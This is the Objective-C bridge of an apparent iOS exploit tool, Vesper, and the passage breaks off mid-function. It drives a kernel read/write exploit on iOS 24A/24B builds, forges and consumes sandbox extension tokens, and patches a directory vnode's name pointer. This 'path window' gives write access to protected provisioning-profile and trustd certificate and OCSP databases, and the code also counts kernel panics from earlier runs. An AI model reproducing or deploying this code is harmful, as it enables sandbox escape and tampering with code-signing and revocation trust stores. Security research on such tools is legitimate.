// TerminusBridge.m — Vesper
// Terminus bring-up, KASLR/ANE kernel R/W, and sandbox token issuance.
// Bridge structure adapted from 34306/FilzaJailed27 terminus_bridge.m (GPL-3.0).
// Terminus is Copyright the Revealer team, GPL-3.0 with exceptions.

#import "TerminusBridge.h"

#import <Foundation/Foundation.h>
#import <errno.h>
#import <fcntl.h>
#import <stdio.h>
#import <stdlib.h>
#import <sys/stat.h>
#import <sys/sysctl.h>
#import <unistd.h>

#import "krw.h"
#import "sandbox_token.h"
#import "target_profile.h"

extern int64_t sandbox_extension_consume(const char *token);

static NSString *const kAttemptsFile = @".terminus_attempts";
static NSString *const kFailuresFile = @".terminus_failures";
static NSString *const kTokensFile = @".terminus_tokens";

// A run that takes the device down never reaches cleanup, so its marker
// survives into the next boot. Two such runs in a row disable the exploit
// until the user resets attempts.
static const NSInteger kMaximumPanics = 2;

// Let the system settle after boot and after an interrupted run; the
// kernel-stack groom and ANE loads are unreliable under memory pressure.
static const double kBootCooldownSeconds = 90;
static const double kRetryCooldownSeconds = 45;

static NSString *gLastStatus;
static NSString *gOwnershipError;
static NSString *gFlagsError;
static void (^gLogHandler)(NSString *line);

// Terminus keeps one kernel context per process; sandbox bring-up and
// ownership changes must never overlap.
static NSLock *VSKernelLock(void) {
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static void VSSetOwnershipError(NSString *text) {
    @synchronized ([NSFileManager class]) {
        gOwnershipError = [text copy];
    }
}

static void VSSetFlagsError(NSString *text) {
    @synchronized ([NSFileManager class]) {
        gFlagsError = [text copy];
    }
}

static NSString *VSSysctlString(const char *name) {
    char value[128] = {0};
    size_t size = sizeof value - 1;
    if (sysctlbyname(name, value, &size, NULL, 0) != 0) return nil;
    return @(value);
}

static NSURL *VSStateURL(NSString *name) {
    NSURL *documents = [NSFileManager.defaultManager
        URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask]
        .firstObject;
    return [documents URLByAppendingPathComponent:name];
}

// Write a state file atomically and durably: temp file, full write loop,
// fsync, rename over the destination, then fsync the parent directory.
static BOOL VSFsyncDirectory(NSString *path) {
    if (!path.length) return NO;
    int fd = open(path.fileSystemRepresentation,
                  O_RDONLY | O_DIRECTORY | O_CLOEXEC);
    if (fd < 0) return NO;
    int result = fsync(fd);
    int saved = errno;
    close(fd);
    errno = saved;
    return result == 0;
}

static BOOL VSWriteStateFileDurable(NSString *name, NSData *data) {
    if (![name isKindOfClass:NSString.class] || !name.length ||
        ![data isKindOfClass:NSData.class]) return NO;
    NSString *path = VSStateURL(name).path;
    if (!path.length) return NO;
    static unsigned long long sequence;
    unsigned long long ticket;
    @synchronized ([NSFileManager class]) {
        sequence++;
        ticket = sequence;
    }
    NSString *tempPath = [path stringByAppendingFormat:@".tmp.%d.%llu",
        (int)getpid(), ticket];
    const char *temp = tempPath.fileSystemRepresentation;
    int fd = open(temp, O_CREAT | O_TRUNC | O_WRONLY | O_CLOEXEC, 0600);
    if (fd < 0) return NO;
    const uint8_t *bytes = (const uint8_t *)data.bytes;
    size_t remaining = (size_t)data.length;
    size_t offset = 0;
    BOOL ok = YES;
    while (remaining > 0) {
        ssize_t written = write(fd, bytes + offset, remaining);
        if (written < 0) {
            if (errno == EINTR) continue;
            ok = NO;
            break;
        }
        if (written == 0) {
            ok = NO;
            break;
        }
        offset += (size_t)written;
        remaining -= (size_t)written;
    }
    if (ok) {
        while (fsync(fd) != 0) {
            if (errno == EINTR) continue;
            ok = NO;
            break;
        }
    }
    if (close(fd) != 0) ok = NO;
    if (!ok) {
        unlink(temp);
        return NO;
    }
    if (rename(temp, path.fileSystemRepresentation) != 0) {
        unlink(temp);
        return NO;
    }
    NSString *parent = [path stringByDeletingLastPathComponent];
    if (!VSFsyncDirectory(parent)) return NO;
    return YES;
}

// Tokens are keyed to the boot they were issued in.
static NSString *VSBootIdentity(void) {
    NSString *session = VSSysctlString("kern.bootsessionuuid");
    if (session.length) return session;
    struct timeval boot = {0};
    size_t size = sizeof boot;
    if (sysctlbyname("kern.boottime", &boot, &size, NULL, 0) != 0) return nil;
    if (boot.tv_sec <= 0) return nil;
    return [NSString stringWithFormat:@"boot-%ld", (long)boot.tv_sec];
}

static void VSNote(NSString *line) {
    NSString *text = line ?: @"";
    NSLog(@"[Terminus] %@", text);
    void (^handler)(NSString *) = nil;
    @synchronized ([NSFileManager class]) {
        handler = gLogHandler;
    }
    if (handler) handler(text);
}

void vesper_note(NSString *line) {
    VSNote(line);
}

static void VSRecordStatus(NSString *status) {
    NSLog(@"[Vesper] %@", status);
    @synchronized ([NSFileManager class]) {
        gLastStatus = [NSString stringWithFormat:@"%@ %@: %@",
            VSSysctlString("hw.machine") ?: @"?",
            VSSysctlString("kern.osversion") ?: @"?", status];
    }
    // Plain status, readable both from the UI after a relaunch and from the
    // Files app (UIFileSharingEnabled).
    [status writeToURL:VSStateURL(@"terminus_status.txt") atomically:YES
               encoding:NSUTF8StringEncoding error:nil];
}

typedef NS_ENUM(NSInteger, VSWriteProbe) {
    VSWriteProbeWritable = 0,
    VSWriteProbeDACBlocked,
    VSWriteProbeSandboxBlocked,
    VSWriteProbeMissing,
    VSWriteProbeReadOnly,
    VSWriteProbeError,
    VSWriteProbeUnlinkBlocked,
};

static NSString *const kHomeProbePath = @"/private/var/mobile";
static NSString *const kMobileDevicePath = @"/private/var/MobileDevice";
static NSString *const kProtectedPath =
    @"/private/var/MobileDevice/ProvisioningProfiles";
static NSString *const kMisDBPath =
    @"/private/var/MobileDevice/ProvisioningProfiles/mis.db";
static NSString *const kWindowStandIn = @"/private/var/tmp";
static NSString *const kWindowStateFile = @".terminus_window";
static NSString *const kWindowOriginalFile = @".terminus_window_orig";
static NSString *const kTrustdParentPath = @"/private/var/protected";
static NSString *const kTrustdPath = @"/private/var/protected/trustd";
static NSString *const kTrustdPrivatePath =
    @"/private/var/protected/trustd/private";
static NSString *const kTrustdDBPath =
    @"/private/var/protected/trustd/valid.sqlite3";
static NSString *const kTrustdOCSPPath =
    @"/private/var/protected/trustd/private/ocspcache.sqlite3";
static NSString *const kTrustdStandInPath = @"/private/var/mobile";
static NSString *const kTrustdWindowStateFile = @".terminus_trustd_window";
static NSString *const kTrustdWindowOriginalFile =
    @".terminus_trustd_window_orig";

// Window-open state is read by VSPathWindowAvailable() during probes while
// an operation is inside the window.
static BOOL gWindowOpenNow;
static NSInteger gWindowDepth;
static BOOL gTrustdWindowOpenNow;
static NSInteger gTrustdWindowDepth;
static BOOL gTrustdWindowKernelHeld;
static NSString *gTrustdWindowDirectory;
static NSString *gTrustdWindowStandIn;
static NSString *gTrustdWindowLastError;
static int gTrustdWindowEnterResult;
static NSDictionary *VSValidStateRecord(NSString *name);
static NSDictionary *VSValidBootRecord(NSString *name);
static BOOL VSPathWindowAvailable(void);
static NSString *VSPathWindowDirectory(void);
static NSString *VSPathWindowStandIn(void);
static BOOL VSRecoverStalePathWindow(NSString **errorOut);
static NSRecursiveLock *VSWindowOperationLock(void);
static void VSSetWindowError(NSString *text);
static void VSSetTrustdWindowError(NSString *text);
static NSString *VSGetTrustdWindowError(void);
static void VSMarkTrustdWindowOpen(NSString *directory, NSString *standIn);
static BOOL VSRestoreStalePathWindowLocked(NSString *originalFile,
                                           NSString **errorOut);
static BOOL VSSaveWindowOriginalNamed(NSString *file, NSString *directory,
                                      NSString *standIn, uint64_t original);
static BOOL VSSaveWindowStateNamed(NSString *file, NSString *directory,
                                   NSString *standIn);
static void VSClearWindowStateNamed(NSString *file);
static NSString *VSPathWindowDirectoryNamed(NSString *file);
static NSString *VSPathWindowStandInNamed(NSString *file);
static NSDictionary<NSString *, NSString *> *VSCachedTokensForThisBuild(
    NSDictionary *cache);

// Create and immediately remove a hidden probe file in `directory`.
// Sandbox denials surface as EPERM; POSIX ownership/mode denials surface as
// EACCES. Keeping those apart tells the UI whether ownership or the sandbox
// is the blocker.
static VSWriteProbe VSProbeDirectory(NSString *directory, int *errorOut) {
    // Unique per process/call so a stale or concurrently-created probe file
    // is never reused or deleted. Only a file this call created is unlinked.
    static unsigned long long sequence;
    unsigned long long ticket;
    @synchronized ([NSFileManager class]) {
        sequence++;
        ticket = sequence;
    }
    NSString *name = [NSString stringWithFormat:
        @".vesper_sbx_probe_%d_%llu_%08x", (int)getpid(), ticket,
        (unsigned int)arc4random()];
    NSString *probe = [directory stringByAppendingPathComponent:name];
    errno = 0;
    int fd = open(probe.fileSystemRepresentation,
                  O_WRONLY | O_CREAT | O_EXCL | O_CLOEXEC, 0600);
    if (fd < 0) {
        int code = errno;
        if (errorOut) *errorOut = code;
        switch (code) {
            case EPERM: return VSWriteProbeSandboxBlocked;
            case EACCES: return VSWriteProbeDACBlocked;
            case ENOENT: return VSWriteProbeMissing;
            case EROFS: return VSWriteProbeReadOnly;
            default: return VSWriteProbeError;
        }
    }
    close(fd);
    errno = 0;
    if (unlink(probe.fileSystemRepresentation) != 0) {
        int code = errno ?: EPERM;
        if (errorOut) *errorOut = code;
        return VSWriteProbeUnlinkBlocked;
    }
    if (errorOut) *errorOut = 0;
    return VSWriteProbeWritable;
}

// Open an existing file read-write without creating or truncating it.
static VSWriteProbe VSProbeOpenWrite(NSString *path, int *errorOut) {
    errno = 0;
    int fd = open(path.fileSystemRepresentation, O_RDWR | O_CLOEXEC);
    if (fd >= 0) {
        close(fd);
        if (errorOut) *errorOut = 0;
        return VSWriteProbeWritable;
    }
    int code = errno;
    if (errorOut) *errorOut = code;
    switch (code) {
        case EPERM: return VSWriteProbeSandboxBlocked;
        case EACCES: return VSWriteProbeDACBlocked;
        case ENOENT: return VSWriteProbeMissing;
        case EROFS: return VSWriteProbeReadOnly;
        default: return VSWriteProbeError;
    }
}

static int VSProbeTraverse(NSString *directory) {
    errno = 0;
    int fd = open(directory.fileSystemRepresentation,
                  O_RDONLY | O_DIRECTORY | O_CLOEXEC);
    if (fd < 0) return errno ?: EIO;
    close(fd);
    return 0;
}

static NSString *VSProbeName(VSWriteProbe probe) {
    switch (probe) {
        case VSWriteProbeWritable: return @"writable";
        case VSWriteProbeDACBlocked: return @"dac-blocked";
        case VSWriteProbeSandboxBlocked: return @"sandbox-blocked";
        case VSWriteProbeMissing: return @"missing";
        case VSWriteProbeReadOnly: return @"read-only-fs";
        case VSWriteProbeUnlinkBlocked: return @"unlink-blocked";
        default: return @"error";
    }
}

static NSString *VSProbeDetail(VSWriteProbe probe, int code) {
    return probe == VSWriteProbeWritable ? @"" :
        [NSString stringWithFormat:@"(errno %d)", code];
}

static NSString *VSSandboxProbeSummary(void) {
    NSMutableArray<NSString *> *parts = [NSMutableArray array];
    int code = 0;
    VSWriteProbe home = VSProbeDirectory(kHomeProbePath, &code);
    [parts addObject:[NSString stringWithFormat:@"%@=%@%@",
        kHomeProbePath, VSProbeName(home), VSProbeDetail(home, code)]];

    int traverse = VSProbeTraverse(kMobileDevicePath);
    if (traverse == 0) {
        [parts addObject:[NSString stringWithFormat:@"%@=traversable",
            kMobileDevicePath]];
    } else {
        VSWriteProbe probe = traverse == EPERM ? VSWriteProbeSandboxBlocked :
            (traverse == EACCES ? VSWriteProbeDACBlocked : VSWriteProbeError);
        [parts addObject:[NSString stringWithFormat:@"%@=%@ (errno %d)",
            kMobileDevicePath, VSProbeName(probe), traverse]];
    }

    code = 0;
    VSWriteProbe pp = VSProbeDirectory(kProtectedPath, &code);
    struct stat st;
    NSString *meta = @"";
    if (lstat(kProtectedPath.fileSystemRepresentation, &st) == 0) {
        meta = [NSString stringWithFormat:@"; %u:%u mode 0%o flags 0x%x",
            (unsigned)st.st_uid, (unsigned)st.st_gid,
            (unsigned)(st.st_mode & 07777), (unsigned)st.st_flags];
    }
    [parts addObject:[NSString stringWithFormat:@"%@=%@%@%@",
        kProtectedPath, VSProbeName(pp), VSProbeDetail(pp, code), meta]];

    code = 0;
    VSWriteProbe db = VSProbeOpenWrite(kMisDBPath, &code);
    [parts addObject:[NSString stringWithFormat:@"mis.db=%@%@",
        VSProbeName(db), VSProbeDetail(db, code)]];

    code = 0;
    VSWriteProbe trustdCreate = VSProbeDirectory(kTrustdPath, &code);
    NSString *trustdMeta = @"";
    if (lstat(kTrustdPath.fileSystemRepresentation, &st) == 0) {
        trustdMeta = [NSString stringWithFormat:@"; %u:%u mode 0%o flags 0x%x",
            (unsigned)st.st_uid, (unsigned)st.st_gid,
            (unsigned)(st.st_mode & 07777), (unsigned)st.st_flags];
    }
    [parts addObject:[NSString stringWithFormat:@"trustd-dir=%@%@%@",
        VSProbeName(trustdCreate), VSProbeDetail(trustdCreate, code),
        trustdMeta]];
    code = 0;
    VSWriteProbe trustdDB = VSProbeOpenWrite(kTrustdDBPath, &code);
    NSString *trustdDBMeta = @"";
    struct stat dbSt;
    if (lstat(kTrustdDBPath.fileSystemRepresentation, &dbSt) == 0) {
        trustdDBMeta = [NSString stringWithFormat:@"; %u:%u mode 0%o flags 0x%x",
            (unsigned)dbSt.st_uid, (unsigned)dbSt.st_gid,
            (unsigned)(dbSt.st_mode & 07777), (unsigned)dbSt.st_flags];
    }
    [parts addObject:[NSString stringWithFormat:@"trustd-db=%@%@%@",
        VSProbeName(trustdDB), VSProbeDetail(trustdDB, code), trustdDBMeta]];
    code = 0;
    VSWriteProbe trustdPriv = VSProbeDirectory(kTrustdPrivatePath, &code);
    [parts addObject:[NSString stringWithFormat:@"trustd-private=%@%@",
        VSProbeName(trustdPriv), VSProbeDetail(trustdPriv, code)]];
    code = 0;
    VSWriteProbe trustdOCSP = VSProbeOpenWrite(kTrustdOCSPPath, &code);
    NSString *trustdOCSPMeta = @"";
    struct stat ocspSt;
    if (lstat(kTrustdOCSPPath.fileSystemRepresentation, &ocspSt) == 0) {
        trustdOCSPMeta = [NSString stringWithFormat:@"; %u:%u mode 0%o flags 0x%x",
            (unsigned)ocspSt.st_uid, (unsigned)ocspSt.st_gid,
            (unsigned)(ocspSt.st_mode & 07777), (unsigned)ocspSt.st_flags];
    }
    [parts addObject:[NSString stringWithFormat:@"trustd-ocsp=%@%@%@",
        VSProbeName(trustdOCSP), VSProbeDetail(trustdOCSP, code),
        trustdOCSPMeta]];

    NSString *window = VSPathWindowDirectory();
    NSString *windowText = window
        ? [NSString stringWithFormat:@"%@->%@", window, VSPathWindowStandIn()]
        : (VSValidBootRecord(kWindowOriginalFile) ? @"stale" : @"none");
    [parts addObject:[NSString stringWithFormat:@"window=%@", windowText]];

    NSString *trustdWindow = @"none";
    if (gTrustdWindowOpenNow) {
        trustdWindow = [NSString stringWithFormat:@"open(%@->%@)",
            gTrustdWindowDirectory ?: @"?",
            gTrustdWindowStandIn ?: @"?"];
    } else if (gTrustdWindowDepth > 0) {
        trustdWindow = @"opening";
    } else if (VSValidBootRecord(kTrustdWindowOriginalFile)) {
        trustdWindow = @"stale";
    }
    [parts addObject:[NSString stringWithFormat:@"trustd-window=%@",
        trustdWindow]];
    NSString *trustdWindowError = VSGetTrustdWindowError();
    if (trustdWindowError.length) {
        [parts addObject:[NSString stringWithFormat:@"trustd-window-err=%@",
            trustdWindowError]];
    }

    char seen[PATH_MAX] = "";
    int fd = open(kTrustdPath.fileSystemRepresentation,
                  O_RDONLY | O_DIRECTORY | O_CLOEXEC);
    if (fd >= 0) {
        if (fcntl(fd, F_GETPATH, seen) == 0) {
            [parts addObject:[NSString stringWithFormat:@"trustd-real=%s",
                seen]];
        }
        close(fd);
    }
    NSDictionary *cache = [NSDictionary
        dictionaryWithContentsOfURL:VSStateURL(kTokensFile)];
    NSDictionary<NSString *, NSString *> *tokens =
        VSCachedTokensForThisBuild(cache);
    if (tokens.count) {
        NSArray<NSString *> *paths = [tokens.allKeys
            sortedArrayUsingSelector:@selector(compare:)];
        [parts addObject:[NSString stringWithFormat:@"tokens=%lu[%@]",
            (unsigned long)tokens.count,
            [paths componentsJoinedByString:@","]]];
    }
    return [parts componentsJoinedByString:@"; "];
}

// The home probe proves the consumed tokens are live in this process.
// MobileDevice only needs traversal (it is root-owned); the create probe in
// ProvisioningProfiles is the real write check. If that create probe is
// denied with EPERM while the tokens are live, a validated directory-vnode
// path window is the fallback (see krw_path_window).
static BOOL VSSandboxBaseTokenLive(void) {
    return VSProbeDirectory(kHomeProbePath, NULL) == VSWriteProbeWritable;
}

static BOOL VSSandboxAllowsProtectedWrites(void) {
    if (!VSSandboxBaseTokenLive()) return NO;
    if (gTrustdWindowOpenNow) return YES;
    VSWriteProbe pp = VSProbeDirectory(kProtectedPath, NULL);
    if (pp == VSWriteProbeWritable) return YES;
    if (pp == VSWriteProbeSandboxBlocked) return VSPathWindowAvailable();
    return NO;
}

static BOOL VSConsumeTokens(NSDictionary<NSString *, NSString *> *tokens,
                            BOOL *anyConsumedOut,
                            BOOL *pathWindowOnlyOut) {
    if (anyConsumedOut) *anyConsumedOut = NO;
    if (pathWindowOnlyOut) *pathWindowOnlyOut = NO;
    if (![tokens isKindOfClass:NSDictionary.class] || !tokens.count) return NO;
    static NSMutableDictionary<NSString *, NSNumber *> *liveHandles;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ liveHandles = [NSMutableDictionary new]; });
    BOOL any = NO;
    for (NSString *path in tokens) {
        NSString *token = tokens[path];
        if (![token isKindOfClass:NSString.class] || !token.length) continue;
        int64_t handle = -1;
        @synchronized (liveHandles) {
            NSNumber *existing = liveHandles[token];
            if (existing) handle = existing.longLongValue;
        }
        if (handle >= 0) {
            // A consumed token lives for the rest of the process; re-consuming
            // the same token again would only leak another extension handle.
            any = YES;
            continue;
        }
        errno = 0;
        handle = sandbox_extension_consume(token.UTF8String);
        int code = handle >= 0 ? 0 : errno;
        NSLog(@"[Terminus] consume %@ -> handle %lld%s", path,
              (long long)handle,
              handle >= 0 ? "" : [[NSString stringWithFormat:@" (errno %d)",
                  code] UTF8String]);
        VSNote([NSString stringWithFormat:@"consume %@ -> handle %lld%@",
            path, (long long)handle,
            handle >= 0 ? @"" : [NSString stringWithFormat:@" (errno %d)", code]]);
        if (handle >= 0) {
            @synchronized (liveHandles) {
                liveHandles[token] = @(handle);
            }
            any = YES;
        }
    }
    BOOL allowed = VSSandboxAllowsProtectedWrites();
    VSNote([NSString stringWithFormat:@"Sandbox probes after token consume: %@",
        VSSandboxProbeSummary()]);
    if (anyConsumedOut) *anyConsumedOut = any;
    if (pathWindowOnlyOut) {
        *pathWindowOnlyOut = any && VSSandboxBaseTokenLive() &&
            VSProbeDirectory(kProtectedPath, NULL) == VSWriteProbeSandboxBlocked;
    }
    return any && allowed;
}

static double VSSecondsSinceBoot(void) {
    struct timeval boot = {0};
    size_t size = sizeof boot;
    if (sysctlbyname("kern.boottime", &boot, &size, NULL, 0) != 0 ||
        boot.tv_sec <= 0) {
        return 1e9;
    }
    return NSDate.date.timeIntervalSince1970 - (double)boot.tv_sec;
}

static void VSRemoveStateFile(NSString *name) {
    [NSFileManager.defaultManager removeItemAtURL:VSStateURL(name) error:nil];
}

// Build identity of the attempt counter; an app update starts clean.
static NSString *VSAttemptStamp(void) {
    NSString *stamp = @(__DATE__ "_" __TIME__);
    return [stamp stringByReplacingOccurrencesOfString:@" " withString:@"_"];
}

static NSString *VSBootTag(void) {
    return [VSBootIdentity() ?: @"-"
        stringByReplacingOccurrencesOfString:@" " withString:@"_"];
}

// Version/build identity of the token cache; an app update invalidates it.
static NSString *VSAppBuildTag(void) {
    NSBundle *bundle = NSBundle.mainBundle;
    NSString *shortVersion =
        [bundle objectForInfoDictionaryKey:@"CFBundleShortVersionString"] ?: @"?";
    NSString *build =
        [bundle objectForInfoDictionaryKey:@"CFBundleVersion"] ?: @"?";
    return [NSString stringWithFormat:@"%@(%@)", shortVersion, build];
}

// A window record is only trusted when it belongs to this boot, this compiled
// build and this app version.
static NSDictionary *VSValidStateRecord(NSString *name) {
    NSDictionary *record =
        [NSDictionary dictionaryWithContentsOfURL:VSStateURL(name)];
    if (![record isKindOfClass:NSDictionary.class]) return nil;
    NSString *boot = VSBootIdentity();
    if (!boot.length || ![record[@"boot"] isEqual:boot]) return nil;
    if (![record[@"stamp"] isEqual:VSAttemptStamp()]) return nil;
    if (![record[@"build"] isEqual:VSAppBuildTag()]) return nil;
    return record;
}

// Crash-recovery records (the saved original v_name pointer) stay valid for
// the whole boot even if the app was updated after the session died, because
// the pointer belongs to the kernel vnode, not to the app build.
static NSDictionary *VSValidBootRecord(NSString *name) {
    NSDictionary *record =
        [NSDictionary dictionaryWithContentsOfURL:VSStateURL(name)];
    if (![record isKindOfClass:NSDictionary.class]) return nil;
    NSString *boot = VSBootIdentity();
    if (!boot.length || ![record[@"boot"] isEqual:boot]) return nil;
    return record;
}

static BOOL VSSaveWindowStateNamed(NSString *file, NSString *directory,
                                   NSString *standIn) {
    NSString *boot = VSBootIdentity();
    if (!boot.length || !directory.length) return NO;
    NSString *standInValue = standIn.length ? standIn : kWindowStandIn;
    NSDictionary *record = @{@"boot": boot, @"stamp": VSAttemptStamp(),
       @"build": VSAppBuildTag(), @"directory": directory,
       @"standIn": standInValue};
    NSError *error = nil;
    NSData *data = [NSPropertyListSerialization dataWithPropertyList:record
        format:NSPropertyListXMLFormat_v1_0 options:0 error:&error];
    if (!data) return NO;
    if (!VSWriteStateFileDurable(file, data)) return NO;
    NSDictionary *check = [NSDictionary
        dictionaryWithContentsOfURL:VSStateURL(file)];
    if (![check isKindOfClass:NSDictionary.class]) return NO;
    if (![check[@"boot"] isEqual:boot] ||
        ![check[@"stamp"] isEqual:record[@"stamp"]] ||
        ![check[@"build"] isEqual:record[@"build"]] ||
        ![check[@"directory"] isEqual:directory] ||
        ![check[@"standIn"] isEqual:standInValue]) return NO;
    return YES;
}

static BOOL VSSaveWindowState(NSString *directory, NSString *standIn) {
    return VSSaveWindowStateNamed(kWindowStateFile, directory, standIn);
}

static void VSClearWindowStateNamed(NSString *file) {
    VSRemoveStateFile(file);
}

static void VSClearWindowState(void) {
    VSClearWindowStateNamed(kWindowStateFile);
}

static NSString *VSPathWindowDirectoryNamed(NSString *file) {
    NSDictionary *record = VSValidStateRecord(file);
    NSString *directory = record[@"directory"];
    return [directory isKindOfClass:NSString.class] && directory.length
        ? directory : nil;
}

static NSString *VSPathWindowStandInNamed(NSString *file) {
    NSDictionary *record = VSValidStateRecord(file);
    NSString *standIn = record[@"standIn"];
    return [standIn isKindOfClass:NSString.class] && standIn.length
        ? standIn : kWindowStandIn;
}

static NSString *VSPathWindowDirectory(void) {
    return VSPathWindowDirectoryNamed(kWindowStateFile);
}

static NSString *VSPathWindowStandIn(void) {
    return VSPathWindowStandInNamed(kWindowStateFile);
}

static BOOL VSDirectoryExistsNotSymlink(NSString *path) {
    if (![path isKindOfClass:NSString.class] || !path.length) return NO;
    struct stat st;
    if (lstat(path.fileSystemRepresentation, &st) != 0) return NO;
    return S_ISDIR(st.st_mode);
}

static BOOL VSPathWindowAvailable(void) {
    // A leftover original-pointer record means the window was not restored
    // cleanly (the app died while it was open). Do not treat the directory as
    // covered until it has been repaired on a live kernel session.
    if (VSValidBootRecord(kWindowOriginalFile)) return NO;
    NSString *directory = VSPathWindowDirectory();
    if (!directory) return NO;
    NSString *standIn = VSPathWindowStandIn();
    if (!VSDirectoryExistsNotSymlink(directory)) return NO;
    if (!VSDirectoryExistsNotSymlink(standIn)) return NO;
    return YES;
}

// Persist the original v_name pointer before the first vnode write so a crash
// while the window is open can be repaired on the next launch. Returns YES
// only when the record was written and reads back with the same pointer; the
// path window must not touch the vnode otherwise.
static BOOL VSSaveWindowOriginalNamed(NSString *file, NSString *directory,
                                      NSString *standIn, uint64_t original) {
    NSString *boot = VSBootIdentity();
    if (!boot.length || !directory.length) return NO;
    // Store the raw pointer as hex: XML property lists only guarantee signed
    // 64-bit integers and kernel pointers are above INT64_MAX.
    NSString *hex = [NSString stringWithFormat:@"%016llx",
        (unsigned long long)original];
    NSDictionary *record = @{@"boot": boot, @"stamp": VSAttemptStamp(),
       @"build": VSAppBuildTag(), @"directory": directory,
       @"standIn": standIn ?: kWindowStandIn,
       @"original": hex};
    NSURL *url = VSStateURL(file);
    NSError *error = nil;
    NSData *data = [NSPropertyListSerialization dataWithPropertyList:record
        format:NSPropertyListXMLFormat_v1_0 options:0 error:&error];
    if (!data) return NO;
    if (!VSWriteStateFileDurable(file, data)) {
        VSRemoveStateFile(file);
        return NO;
    }
    NSDictionary *check = [NSDictionary dictionaryWithContentsOfURL:url];
    if (![check isKindOfClass:NSDictionary.class] ||
        ![check[@"boot"] isEqual:boot] ||
        ![check[@"directory"] isEqual:directory] ||
        ![check[@"original"] isEqual:hex]) {
        VSRemoveStateFile(file);
        return NO;
    }
    return YES;
}

static BOOL VSSaveWindowOriginal(NSString *directory, NSString *standIn,
                                 uint64_t original) {
    return VSSaveWindowOriginalNamed(kWindowOriginalFile, directory, standIn,
                                     original);
}

// A cache file is only usable when it was issued in this boot, by this
// compiled build, for this app version. Anything else is stale and ignored.
static NSDictionary<NSString *, NSString *> *VSCachedTokensForThisBuild(
    NSDictionary *cache) {
    NSString *boot = VSBootIdentity();
    NSDictionary<NSString *, NSString *> *tokens =
        (NSDictionary<NSString *, NSString *> *)cache[@"tokens"];
    if (!boot.length || !cache || ![cache[@"boot"] isEqual:boot]) return nil;
    if (![cache[@"stamp"] isEqual:VSAttemptStamp()]) return nil;
    if (![cache[@"build"] isEqual:VSAppBuildTag()]) return nil;
    if (![tokens isKindOfClass:NSDictionary.class] || !tokens.count) return nil;
    return tokens;
}

// Count of runs that were armed for this build and whose boot never reached
// cleanup: each one is a run that panicked or was killed mid-exploit.
static NSInteger VSInterruptedRunCount(void) {
    NSString *raw = [[NSString
        stringWithContentsOfURL:VSStateURL(kAttemptsFile)
                       encoding:NSUTF8StringEncoding error:nil]
        stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceAndNewlineCharacterSet];
    NSArray<NSString *> *saved = [raw componentsSeparatedByString:@" "];
    if (saved.count != 3 || ![saved[1] isEqual:VSAttemptStamp()]) return 0;
    return saved[0].integerValue + ([saved[2] isEqual:VSBootTag()] ? 0 : 1);
}

NSInteger vesper_interrupted_run_count(void) {
    return VSInterruptedRunCount();
}

bool vesper_attempts_blocked(void) {
    return VSInterruptedRunCount() >= kMaximumPanics;
}

NSString *vesper_persisted_status(void) {
    NSString *text = [[NSString
        stringWithContentsOfURL:VSStateURL(@"terminus_status.txt")
                       encoding:NSUTF8StringEncoding error:nil]
        stringByTrimmingCharactersInSet:NSCharacterSet.whitespaceAndNewlineCharacterSet];
    return text.length ? text : nil;
}

// Consecutive failed runs of this build; a success clears it.
static NSInteger VSNoteFailure(BOOL failed) {
    NSURL *url = VSStateURL(kFailuresFile);
    if (!failed) {
        [NSFileManager.defaultManager removeItemAtURL:url error:nil];
        return 0;
    }
    NSInteger count = [[NSString stringWithContentsOfURL:url
        encoding:NSUTF8StringEncoding error:nil] integerValue] + 1;
    NSData *payload = [[NSString stringWithFormat:@"%ld\n", (long)count]
        dataUsingEncoding:NSUTF8StringEncoding];
    if (payload) {
        VSWriteStateFileDurable(kFailuresFile, payload);
    }
    return count;
}

bool vesper_build_supported(void) {
    NSString *machine = VSSysctlString("hw.machine");
    NSString *build = VSSysctlString("kern.osversion");
    if (![machine hasPrefix:@"iPhone"] && ![machine hasPrefix:@"iPad"]) {
        return false;
    }
    if (!([build hasPrefix:@"24A"] || [build hasPrefix:@"24B"])) return false;
    // Release builds end in a digit; beta suffixes end in a lowercase letter.
    unichar last = build.length ? [build characterAtIndex:build.length - 1] : 0;
    if (last >= 'a' && last <= 'z') return false;
    return true;
}

bool vesper_profile_is_static(void) {
    NSString *machine = VSSysctlString("hw.machine");
    NSString *build = VSSysctlString("kern.osversion");
    if (!machine.length || !build.length) return false;
    return KRWTargetProfileFind(machine, build) != NULL;
}

NSString *vesper_target_summary(void) {
    NSString *machine = VSSysctlString("hw.machine") ?: @"?";
    NSString *build = VSSysctlString("kern.osversion") ?: @"?";
    const KRWTargetProfile *profile = KRWTargetProfileFind(machine, build);
    if (profile) {
        NSString *name = KRWTargetProfileName(profile) ?: machine.lowercaseString;
        return [NSString stringWithFormat:@"%@ · built-in", name];
    }
    if (!vesper_build_supported()) {
        return [NSString stringWithFormat:@"%@ %@ · unsupported", machine, build];
    }
    return [NSString stringWithFormat:@"%@-%@ · KPF auto", machine.lowercaseString, build];
}

void vesper_set_log_handler(void (^handler)(NSString *line)) {
    @synchronized ([NSFileManager class]) {
        gLogHandler = handler ? [handler copy] : nil;
    }
}

bool vesper_tokens_cached_for_boot(void) {
    NSDictionary *cache =
        [NSDictionary dictionaryWithContentsOfURL:VSStateURL(kTokensFile)];
    return VSCachedTokensForThisBuild(cache) != nil;
}

bool vesper_widen_sandbox_access(void) {
    static BOOL widened = NO;
    NSRecursiveLock *windowLock = VSWindowOperationLock();
    [windowLock lock];
    [VSKernelLock() lock];
    BOOL ok = widened;
    NSString *failure = nil;
    if (!ok) {
        if (!krw_is_ready()) {
            failure = @"kernel read/write is not ready";
        } else {
            krw_log_block_t logger = ^(NSString *line) { VSNote(line); };
            NSDictionary<NSString *, NSString *> *result =
                krw_sandbox_issue_tokens(@[], logger, &failure);
            ok = result != nil;
            if (ok) widened = YES;
            if (!ok && !failure.length) failure = @"unknown error";
        }
        VSNote([NSString stringWithFormat:@"sandbox widen fallback %@%@",
            ok ? @"ok" : @"FAILED",
            failure.length ? [NSString stringWithFormat:@": %@", failure] : @""]);
    }
    [VSKernelLock() unlock];
    [windowLock unlock];
    return ok;
}

bool vesper_consume_cached_tokens(void) {
    NSDictionary *cache =
        [NSDictionary dictionaryWithContentsOfURL:VSStateURL(kTokensFile)];
    NSDictionary<NSString *, NSString *> *tokens =
        VSCachedTokensForThisBuild(cache);
